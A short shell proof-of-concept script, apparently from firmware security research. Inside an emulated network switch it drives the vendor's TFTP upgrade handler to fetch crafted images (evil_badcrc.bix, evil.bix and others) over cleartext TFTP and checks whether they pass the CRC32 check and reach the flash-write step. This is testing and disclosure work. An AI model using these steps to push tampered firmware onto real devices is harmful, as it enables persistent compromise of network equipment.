#!/bin/sh
# B15-06 PoC - executed inside the emulated switch with the vendor's unmodified binaries.
# Each case = the device's own "upgrade from TFTP" job (handler -f web_tftp_action dl_fw):
#   busybox tftp -g (cleartext) -> libsal sal_sys_fwImageCrc32_check() -> sal_sys_fwImage_write().
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
echo "--- flash: the /dev/mtdchar* nodes have no driver on the QEMU Malta board"
ls -l /dev/mtdchar6
rm -f /tmp/probe.bix
tftp -g -l /tmp/probe.bix -r orig.bix 10.0.2.2 > /dev/null 2>&1
echo "[net] control fetch of the vendor image: $(ls -l /tmp/probe.bix 2>&1)"
case_run() {                                                  # $1 = image file on the TFTP server
	rm -f /tmp/tmp_vmlinux.bix /tmp/tftp_uploadfail /tmp/tftp_uploadsize /tmp/tmp_img_write_status
	# handler reads it with fscanf("%s %% %s %% %s %% %d %% %s %% %s"): protocol %server %file %partition %user %ip
	echo "tftp %10.0.2.2 %$1 %0 %WEB %192.168.1.66" > /tmp/tftp_write2partition
	echo "--- upgrade case: $1"
	handler -f web_tftp_action dl_fw
	echo "[result] $1"
	echo "        /tmp/tftp_uploadfail = '$(cat /tmp/tftp_uploadfail 2>/dev/null)'"
	echo "        downloaded image      = $(ls -l /tmp/tmp_vmlinux.bix 2>&1)"
	echo "        /tmp/tftp_uploadsize  = '$(cat /tmp/tftp_uploadsize 2>/dev/null)'"
	echo "        /tmp/tmp_img_write_status = '$(cat /tmp/tmp_img_write_status 2>/dev/null)'"
}
case_run evil_badcrc.bix
case_run evil_badmagic.bix
case_run evil.bix
case_run orig.bix
